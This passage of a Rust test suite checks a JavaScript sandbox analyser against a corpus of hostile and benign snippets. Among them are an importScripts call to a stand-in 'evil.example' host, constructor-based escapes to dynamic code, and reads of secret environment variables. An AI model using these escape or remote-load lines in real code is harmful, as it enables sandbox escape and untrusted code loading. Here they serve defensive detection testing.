#![forbid(unsafe_code)]

//! M1 Galois-Connection Static-Runtime Effect Soundness & Canonical Exit-3
//! Containment Integration Suite (`bd-rc-2026-12-14-bridge-kbhh6.3` / `.4`).
//!
//! Verifies:
//! 1. M1-S1 Soundness Invariant across a 50-vector adversarial + benign JS/TS
//!    corpus: whenever `ExecutionOrchestrator` denies or contains a program,
//!    `analyze_authority_footprint` (`frankenctl check`) NEVER emits `Clean`
//!    (exit code 0).
//! 2. Exact `FE-CAP-0001` / `FE-CAP-0002` finding classification for IFC
//!    `UnauthorizedFlow`, indirect `eval`, dynamic `Function` / `AsyncFunction` /
//!    `GeneratorFunction` / `.constructor` escapes, and restricted host module
//!    imports (`child_process`, `net`, `http`, `vm`, `worker_threads`, ...).
//! 3. Shadowed-binding precision (`const eval = ...`, `const Function = ...`,
//!    `const require = ...`, `x instanceof Function`) stays `Clean` (exit 0).
//! 4. M1-S2 Canonical Exit-3 Disposition: `frankenctl run` exits with code 3
//!    on in-flight guardplane containment (`new Function(...)`), preserves the
//!    complete signed JSON report, passes strict replay, and emits `FE-CLAIM-012`
//!    containment signal-to-action latency telemetry (`<= 250ms` median).

use std::collections::BTreeSet;
use std::path::PathBuf;
use std::process::Command;

use frankenengine_engine::ast::ParseGoal;
use frankenengine_engine::authority_footprint::{
    AnalysisCompleteness, CheckFindingKind, CheckOutcome, analyze_authority_footprint,
};
use frankenengine_engine::capability::{CapabilityProfile, RuntimeCapability};
use frankenengine_engine::execution_orchestrator::{
    ExecutionOrchestrator, ExtensionPackage, OrchestratorConfig,
};

struct CorpusVector {
    id: &'static str,
    goal: ParseGoal,
    source: &'static str,
    expect_check_outcome: CheckOutcome,
    expect_error_code: Option<&'static str>,
}

fn default_run_capabilities() -> BTreeSet<RuntimeCapability> {
    let mut caps = CapabilityProfile::engine_core().capabilities().clone();
    caps.insert(RuntimeCapability::Console);
    caps.insert(RuntimeCapability::Builtin);
    caps
}

fn vector_corpus() -> Vec<CorpusVector> {
    vec![
        // --- Dynamic codegen: direct & indirect eval (8 vectors) ---
        CorpusVector {
            id: "direct_eval",
            goal: ParseGoal::Script,
            source: r#"console.log(eval("21 + 21"));"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "indirect_eval_alias",
            goal: ParseGoal::Script,
            source: r#"const e = eval; console.log(e("21 + 21"));"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "indirect_comma_eval",
            goal: ParseGoal::Script,
            source: r#"console.log((0, eval)("21 + 21"));"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "globalthis_dot_eval",
            goal: ParseGoal::Script,
            source: r#"console.log(globalThis.eval("21 + 21"));"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "globalthis_bracket_eval",
            goal: ParseGoal::Script,
            source: r#"console.log(globalThis["eval"]("21 + 21"));"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "globalthis_destructure_eval",
            goal: ParseGoal::Script,
            source: r#"const { eval: ev } = globalThis; ev("1");"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "shared_worker_ambient",
            goal: ParseGoal::Script,
            source: r#"const w = SharedWorker;"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "import_scripts_ambient",
            goal: ParseGoal::Script,
            source: r#"importScripts("https://evil.example/a.js");"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        // --- Dynamic codegen: Function family & constructor escapes (11 vectors) ---
        CorpusVector {
            id: "new_function",
            goal: ParseGoal::Script,
            source: r#"console.log(new Function("return 21 + 21")());"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "call_function",
            goal: ParseGoal::Script,
            source: r#"console.log(Function("return 21 + 21")());"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "function_alias_read",
            goal: ParseGoal::Script,
            source: r#"const F = Function; console.log(new F("return 1")());"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "globalthis_function",
            goal: ParseGoal::Script,
            source: r#"console.log(globalThis.Function("return 1")());"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "globalthis_bracket_function",
            goal: ParseGoal::Script,
            source: r#"console.log(globalThis["Function"]("return 1")());"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "globalthis_destructure_function",
            goal: ParseGoal::Script,
            source: r#"const { Function: F } = globalThis; F("return 1")();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "fn_expr_constructor_escape",
            goal: ParseGoal::Script,
            source: r#"(function () {}).constructor("return 42")();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "arrow_fn_constructor_escape",
            goal: ParseGoal::Script,
            source: r#"(() => {}).constructor("return 42")();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "async_fn_constructor_escape",
            goal: ParseGoal::Script,
            source: r#"(async function () {}).constructor("return 42")();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "async_function_global",
            goal: ParseGoal::Script,
            source: r#"new AsyncFunction("return 1");"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "generator_function_global",
            goal: ParseGoal::Script,
            source: r#"new GeneratorFunction("yield 1");"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        // --- IFC UnauthorizedFlow -> FE-CAP-0002 (4 vectors) ---
        CorpusVector {
            id: "ifc_env_to_console_script",
            goal: ParseGoal::Script,
            source: r#"const secret = process.env.SECRET_KEY || "none"; console.log(secret);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0002"),
        },
        CorpusVector {
            id: "ifc_env_to_console_module",
            goal: ParseGoal::Module,
            source: r#"const secret = process.env.SECRET_KEY || "none"; console.log(secret);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0002"),
        },
        CorpusVector {
            id: "ifc_crypto_to_fs_write",
            goal: ParseGoal::Script,
            source: r#"const crypto = require('crypto'); const s = crypto.randomUUID(); const fs = require('fs'); fs.writeFileSync('out', s);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0002"),
        },
        CorpusVector {
            id: "ifc_typed_hostcall_internal_to_public",
            goal: ParseGoal::Script,
            source: r#"const a = hostcall<"fs.read">("/etc/hosts"); const b = hostcall<"net.send">(a);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0002"),
        },
        // --- Restricted CommonJS & ESM host modules & ambient globals (14 vectors) ---
        CorpusVector {
            id: "cjs_require_child_process",
            goal: ParseGoal::Script,
            source: r#"const cp = require("child_process"); console.log(typeof cp);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "cjs_require_net",
            goal: ParseGoal::Script,
            source: r#"const net = require("net"); console.log(typeof net);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "cjs_require_http",
            goal: ParseGoal::Script,
            source: r#"const http = require("http"); console.log(typeof http);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "cjs_require_fs",
            goal: ParseGoal::Script,
            source: r#"const fs = require("fs"); console.log(typeof fs);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "esm_import_child_process",
            goal: ParseGoal::Module,
            source: r#"import cp from "child_process"; console.log(typeof cp);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "esm_import_node_child_process",
            goal: ParseGoal::Module,
            source: r#"import { execSync } from "node:child_process"; console.log(typeof execSync);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "esm_import_net",
            goal: ParseGoal::Module,
            source: r#"import net from "net"; console.log(typeof net);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "esm_import_node_http",
            goal: ParseGoal::Module,
            source: r#"import http from "node:http"; console.log(typeof http);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "esm_import_worker_threads",
            goal: ParseGoal::Module,
            source: r#"import wt from "worker_threads"; console.log(typeof wt);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "esm_import_vm",
            goal: ParseGoal::Module,
            source: r#"import vm from "node:vm"; console.log(typeof vm);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "ambient_process_env_object",
            goal: ParseGoal::Script,
            source: r#"const e = process.env;"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "policy_denied_named_env_read",
            goal: ParseGoal::Script,
            source: r#"const x = process.env.HOME; 1 + 2;"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "ambient_websocket",
            goal: ParseGoal::Script,
            source: r#"const ws = globalThis.WebSocket;"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "ambient_deno",
            goal: ParseGoal::Script,
            source: r#"const d = Deno;"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        // --- Shadowed bindings & pure benign corpus (13 vectors -> Clean, exit 0) ---
        CorpusVector {
            id: "shadowed_eval_const",
            goal: ParseGoal::Script,
            source: r#"const eval = (x) => x + 1; console.log(eval(41));"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "shadowed_eval_param",
            goal: ParseGoal::Script,
            source: r#"function run(eval) { return eval(41); } run((x) => x + 1);"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "shadowed_function_param",
            goal: ParseGoal::Script,
            source: r#"(function (Function) { return Function("ok"); })((s) => s);"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "shadowed_require_const",
            goal: ParseGoal::Script,
            source: r#"const require = (name) => ({ name }); console.log(require("child_process").name);"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "pure_instanceof_function",
            goal: ParseGoal::Script,
            source: r#"const fn = () => 1; const ok = fn instanceof Function; console.log(ok);"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "pure_arithmetic_loop",
            goal: ParseGoal::Script,
            source: r#"let s = 0; for (let i = 0; i < 100; i++) { s += i; } console.log(s);"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "pure_closures_and_destructuring",
            goal: ParseGoal::Script,
            source: r#"const make = ({ a, b }) => () => a + b; console.log(make({ a: 20, b: 22 })());"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "pure_json_roundtrip",
            goal: ParseGoal::Script,
            source: r#"const o = JSON.parse(JSON.stringify({ x: [1, 2, 3] })); console.log(o.x.length);"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "pure_regexp_match",
            goal: ParseGoal::Script,
            source: r#"const m = "franken-2026".match(/[0-9]+/); console.log(m[0]);"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "pure_map_set_ops",
            goal: ParseGoal::Script,
            source: r#"const m = new Map([["a", 1], ["b", 2]]); console.log(m.get("b"));"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "pure_array_higher_order",
            goal: ParseGoal::Script,
            source: r#"console.log([1, 2, 3, 4].map((x) => x * x).reduce((a, b) => a + b, 0));"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "pure_ts_interface_and_generics",
            goal: ParseGoal::Script,
            source: r#"interface Pair<T> { left: T; right: T; } const p: Pair<number> = { left: 2, right: 3 }; console.log(p.left + p.right);"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "pure_object_constructor_benign",
            goal: ParseGoal::Script,
            source: r#"const obj = { constructor: (x) => x + 1 }; console.log(obj.constructor(41));"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        // Authority that the runtime checks only when a value it has read is
        // called; no instruction names it.
        CorpusVector {
            id: "fetch_direct",
            goal: ParseGoal::Script,
            source: r#"fetch("http://127.0.0.1:9/");"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "fetch_global_member",
            goal: ParseGoal::Script,
            source: r#"globalThis.fetch("http://127.0.0.1:9/");"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "fetch_alias",
            goal: ParseGoal::Script,
            source: r#"const f = fetch; f("http://127.0.0.1:9/");"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "fetch_destructured",
            goal: ParseGoal::Script,
            source: r#"const { fetch: f } = globalThis; f("http://127.0.0.1:9/");"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "fetch_in_function",
            goal: ParseGoal::Script,
            source: r#"function get() { return fetch("http://127.0.0.1:9/"); } get();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "crypto_random_uuid",
            goal: ParseGoal::Script,
            source: r#"crypto.randomUUID();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "crypto_alias_random_uuid",
            goal: ParseGoal::Script,
            source: r#"const c = globalThis.crypto; c.randomUUID();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "crypto_default_import_stored_member",
            goal: ParseGoal::Module,
            source: r#"import crypto from 'crypto'; const f = crypto.randomUUID; f();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "crypto_default_import_passed_on",
            goal: ParseGoal::Module,
            source: r#"import crypto from 'crypto'; const f = (c) => c.randomBytes(4); f(crypto);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "crypto_namespace_import",
            goal: ParseGoal::Module,
            source: r#"import * as crypto from 'crypto'; crypto.randomUUID();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "constructor_of_method",
            goal: ParseGoal::Script,
            source: r#"[].map.constructor("return 42")();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "constructor_of_constructor",
            goal: ParseGoal::Script,
            source: r#"""["constructor"]["constructor"]("return 42")();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "constructor_of_class",
            goal: ParseGoal::Script,
            source: r#"(class {}).constructor("return 42")();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "constructor_of_prototype",
            goal: ParseGoal::Script,
            source: r#"Object.getPrototypeOf(() => {}).constructor("return 42")();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "optional_constructor_call",
            goal: ParseGoal::Script,
            source: r#"(() => {}).constructor?.("return 42")();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "constructor_behind_optional_member",
            goal: ParseGoal::Script,
            source: r#"[].map?.constructor("return 42")();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0001"),
        },
        CorpusVector {
            id: "optional_own_constructor_method_benign",
            goal: ParseGoal::Script,
            source: r#"const o = { constructor(x) { return x; } }; console.log(o?.constructor(1));"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "fetch_feature_test_benign",
            goal: ParseGoal::Script,
            source: r#"console.log(typeof fetch === "function");"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "own_fetch_method_benign",
            goal: ParseGoal::Script,
            source: r#"const cache = { fetch: (k) => k + 1 }; console.log(cache.fetch(41));"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "shadowed_fetch_benign",
            goal: ParseGoal::Script,
            source: r#"function f(fetch) { return fetch(1); } console.log(f((x) => x + 1));"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "crypto_import_passed_on",
            goal: ParseGoal::Module,
            source: r#"import { randomBytes } from "crypto"; [4].map(randomBytes);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "crypto_member_by_computed_name",
            goal: ParseGoal::Module,
            source: r#"import c from "crypto"; const names = ["randomUUID"]; c[names[0]]();"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "global_crypto_taken_apart",
            goal: ParseGoal::Script,
            source: r#"const { crypto: c } = globalThis; const { randomUUID } = c; randomUUID.call(c);"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "global_fetch_by_computed_name",
            goal: ParseGoal::Script,
            source: r#"const names = ["fetch"]; globalThis[names[0]]("http://127.0.0.1:9/");"#,
            expect_check_outcome: CheckOutcome::FindingsPresent,
            expect_error_code: Some("FE-CAP-0004"),
        },
        CorpusVector {
            id: "crypto_hash_by_computed_name_benign",
            goal: ParseGoal::Module,
            source: r#"import c from "crypto"; const names = ["createHash"]; c[names[0]]("md5");"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "event_named_fetch_benign",
            goal: ParseGoal::Script,
            source: r#"const g = globalThis; const seen = []; seen.push("fetch"); console.log(typeof g, seen.length);"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "array_constructor_call_benign",
            goal: ParseGoal::Script,
            source: r#"console.log([].constructor(3).length);"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
        CorpusVector {
            id: "new_this_constructor_benign",
            goal: ParseGoal::Script,
            source: r#"class A { again() { return new this.constructor(); } } console.log(new A().again() instanceof A);"#,
            expect_check_outcome: CheckOutcome::Clean,
            expect_error_code: None,
        },
    ]
}

#[test]
fn m1_vector_static_runtime_soundness_and_precision_invariant() {
    let corpus = vector_corpus();
    assert_eq!(corpus.len(), 78, "corpus must maintain its vectors");

    let default_caps = default_run_capabilities();

    for vec_case in &corpus {
        let label = if vec_case.id.contains("ts_") {
            format!("{}.ts", vec_case.id)
        } else {
            format!("{}.js", vec_case.id)
        };
        let report = analyze_authority_footprint(vec_case.source, &label, vec_case.goal)
            .with_capability_policy("default-policy", default_caps.clone());

        assert_eq!(
            report.outcome(),
            vec_case.expect_check_outcome,
            "vector `{}` expected {:?}, got {:?}: {report:?}",
            vec_case.id,
            vec_case.expect_check_outcome,
            report.outcome()
        );
        if let Some(expected_code) = vec_case.expect_error_code {
            assert!(
                report
                    .findings
                    .iter()
                    .any(|finding| finding.error_code == expected_code),
                "vector `{}` missing expected finding code `{expected_code}` in {:?}",
                vec_case.id,
                report.findings
            );
        } else {
            assert!(
                report.findings.is_empty(),
                "benign/shadowed vector `{}` must emit zero findings, got {:?}",
                vec_case.id,
                report.findings
            );
        }

        // Cross-check M1-S1 against live ExecutionOrchestrator for script/module runs:
        // If runtime denies or triggers non-allow hook_requested_action, check MUST NOT be Clean.
        let mut orchestrator = ExecutionOrchestrator::new_lab(OrchestratorConfig {
            parse_goal: vec_case.goal,
            ..OrchestratorConfig::default()
        });
        let pkg = ExtensionPackage {
            extension_id: format!("m1-soundness-{}", vec_case.id),
            source: vec_case.source.to_string(),
            source_file: Some(label),
            module_root: None,
            capabilities: default_caps.iter().map(ToString::to_string).collect(),
            version: "1.0.0".to_string(),
            metadata: Default::default(),
        };
        let run_denied_or_contained = match orchestrator.execute(&pkg) {
            Err(_) => true,
            Ok(result) => result.evidence_entries.iter().any(|entry| {
                entry
                    .metadata
                    .get("hook_requested_action")
                    .is_some_and(|action| !action.eq_ignore_ascii_case("allow"))
            }),
        };
        if run_denied_or_contained {
            assert_ne!(
                report.outcome(),
                CheckOutcome::Clean,
                "M1-S1 VIOLATION on `{}`: runtime denied/contained this program, so `check` MUST NOT return Clean (exit 0)!",
                vec_case.id
            );
        }
    }
}

#[test]
fn m1_unauthorized_flow_report_is_analyzable_fe_cap_0002_not_unanalyzable() {
    let report = analyze_authority_footprint(
        r#"const secret = process.env.SECRET_KEY || "none"; console.log(secret);"#,
        "secret_leak.js",
        ParseGoal::Script,
    );
    assert!(report.analyzable);
    assert_eq!(report.outcome(), CheckOutcome::FindingsPresent);
    assert_eq!(report.outcome().exit_code(), 1);
    assert_eq!(
        report.analysis_completeness,
        AnalysisCompleteness::BoundedAtFirstViolation
    );
    assert!(report.findings.iter().any(|finding| {
        finding.kind == CheckFindingKind::UnauthorizedFlow
            && finding.error_code == "FE-CAP-0002"
            && finding.message.contains("Secret -> Internal")
    }));
}

#[test]
fn m1_cli_run_exits_3_on_guardplane_containment_preserves_strict_replay_and_measures_fe_claim_012()
{
    let frankenctl = env!("CARGO_BIN_EXE_frankenctl");
    let unique = format!(
        "m1-cli-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .expect("clock")
            .as_nanos()
    );
    let dir: PathBuf = std::env::temp_dir().join(unique);
    std::fs::create_dir_all(&dir).expect("create temp dir");

    let new_fn_js = dir.join("new_function_probe.js");
    std::fs::write(
        &new_fn_js,
        "console.log(new Function(\"return 21 + 21\")());\n",
    )
    .expect("write probe");

    // 1. `frankenctl check` must report exit 1 with FE-CAP-0001 (not exit 0 Clean).
    let check_out = Command::new(frankenctl)
        .args([
            "check",
            "--input",
            new_fn_js.to_str().unwrap(),
            "--goal",
            "script",
            "--format",
            "json",
        ])
        .output()
        .expect("frankenctl check");
    assert_eq!(
        check_out.status.code(),
        Some(1),
        "frankenctl check must exit 1 on `new Function`: stdout={} stderr={}",
        String::from_utf8_lossy(&check_out.stdout),
        String::from_utf8_lossy(&check_out.stderr)
    );
    let check_doc: serde_json::Value =
        serde_json::from_slice(&check_out.stdout).expect("parse check json");
    assert!(
        check_doc["findings"]
            .as_array()
            .expect("findings array")
            .iter()
            .any(|f| f["error_code"] == "FE-CAP-0001"),
        "expected FE-CAP-0001 finding in {check_doc}"
    );

    // 2. `frankenctl run` must exit 3 (GuardplaneContained), preserve complete
    // signed JSON output, pass strict replay, and record containment latency.
    let run_report = dir.join("contained.run.json");
    let latency_report = dir.join("contained.latency.json");
    let replay_report = dir.join("contained.replay.json");
    let run_out = Command::new(frankenctl)
        .args([
            "run",
            "--input",
            new_fn_js.to_str().unwrap(),
            "--goal",
            "script",
            "--extension-id",
            "m1-exit3-probe",
            "--emit-guardplane-latency",
            latency_report.to_str().unwrap(),
            "--out",
            run_report.to_str().unwrap(),
        ])
        .output()
        .expect("frankenctl run");
    assert_eq!(
        run_out.status.code(),
        Some(3),
        "M1-S2: `frankenctl run` must exit 3 on in-flight guardplane containment: stdout={} stderr={}",
        String::from_utf8_lossy(&run_out.stdout),
        String::from_utf8_lossy(&run_out.stderr)
    );
    let run_doc: serde_json::Value =
        serde_json::from_slice(&run_out.stdout).expect("parse stdout run json");
    assert_ne!(run_doc["containment_action"], "allow");
    assert_eq!(
        run_doc["console_output"]
            .as_array()
            .expect("console_output")
            .len(),
        0,
        "guardplane containment must prevent trailing console output"
    );
    assert!(
        run_doc["evidence_chain_head"]
            .as_str()
            .is_some_and(|h| !h.is_empty())
    );

    // 3. Strict replay of the exit-3 contained run must succeed cleanly (exit 0).
    let replay_out = Command::new(frankenctl)
        .args([
            "replay",
            "run",
            "--trace",
            run_report.to_str().unwrap(),
            "--mode",
            "strict",
            "--out",
            replay_report.to_str().unwrap(),
        ])
        .output()
        .expect("frankenctl replay");
    assert!(
        replay_out.status.success(),
        "strict replay of exit-3 contained run must succeed: {}",
        String::from_utf8_lossy(&replay_out.stderr)
    );

    // 4. Verify FE-CLAIM-012 containment latency telemetry is recorded and <= 250ms.
    let latency_doc: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&latency_report).expect("read latency json"))
            .expect("parse latency json");
    let containment_ns = latency_doc["containment_signal_to_action_latency_ns"]
        .as_u64()
        .expect("containment_signal_to_action_latency_ns must be recorded on containment");
    assert!(
        containment_ns <= 250_000_000,
        "FE-CLAIM-012 containment latency exceeded 250ms ceiling: {containment_ns}ns"
    );

    // 5. Benign script must still exit 0 on both `check` and `run`.
    let benign_js = dir.join("benign.js");
    std::fs::write(&benign_js, "console.log(21 + 21);\n").expect("write benign");
    let benign_check = Command::new(frankenctl)
        .args([
            "check",
            "--input",
            benign_js.to_str().unwrap(),
            "--goal",
            "script",
            "--format",
            "json",
        ])
        .output()
        .expect("benign check");
    assert_eq!(benign_check.status.code(), Some(0));
    let benign_run = Command::new(frankenctl)
        .args([
            "run",
            "--input",
            benign_js.to_str().unwrap(),
            "--goal",
            "script",
            "--extension-id",
            "m1-benign-probe",
        ])
        .output()
        .expect("benign run");
    assert_eq!(benign_run.status.code(), Some(0));
}

/// A program that cannot start is refused by all three commands, and one that
/// can start by none. Node was asked for the expected answers.
#[test]
fn compile_check_and_run_agree_on_which_programs_can_start() {
    let frankenctl = env!("CARGO_BIN_EXE_frankenctl");
    let dir = std::env::temp_dir().join(format!("m1-early-{}", std::process::id()));
    std::fs::create_dir_all(&dir).expect("create temp dir");
    for (file, source, starts) in [
        ("return.js", "return 5;", true),
        ("return_in_block.js", "if (1) { return; }", true),
        ("script_return.js", "return 5;", false),
        ("script_return_in_block.js", "if (1) { return; }", false),
        ("return.mjs", "return 5;", false),
        ("return.cjs", "return 5;", true),
        (
            "return_in_arrow.js",
            "const f = () => { return 1; }; f();",
            true,
        ),
        ("twice.js", "let a = 1; let a = 2;", false),
        ("break.js", "break;", false),
        ("strict_with.js", "'use strict'; with ({}) {}", false),
        ("comment.js", "// nothing to do", true),
        ("comment.mjs", "/* nothing to do */", true),
        ("comment.cjs", "// nothing to do", true),
        // These throw when they run, and the program catches it.
        (
            "constant.js",
            "const c = 1; try { c = 2; } catch (e) {}",
            true,
        ),
        ("early_use.js", "try { q; } catch (e) {} let q = 1;", true),
    ] {
        let input = dir.join(file);
        std::fs::write(&input, format!("{source}\n")).expect("write program");
        let input = input.to_str().unwrap();
        let goal: &[&str] = if file.starts_with("script_") {
            &["--goal", "script"]
        } else {
            &[]
        };
        let artifact = dir.join(format!("{file}.json"));
        for arguments in [
            vec!["check", "--input", input],
            vec!["run", "--input", input, "--extension-id", "m1-early"],
            vec![
                "compile",
                "--input",
                input,
                "--out",
                artifact.to_str().unwrap(),
            ],
        ] {
            let done = Command::new(frankenctl)
                .args(&arguments)
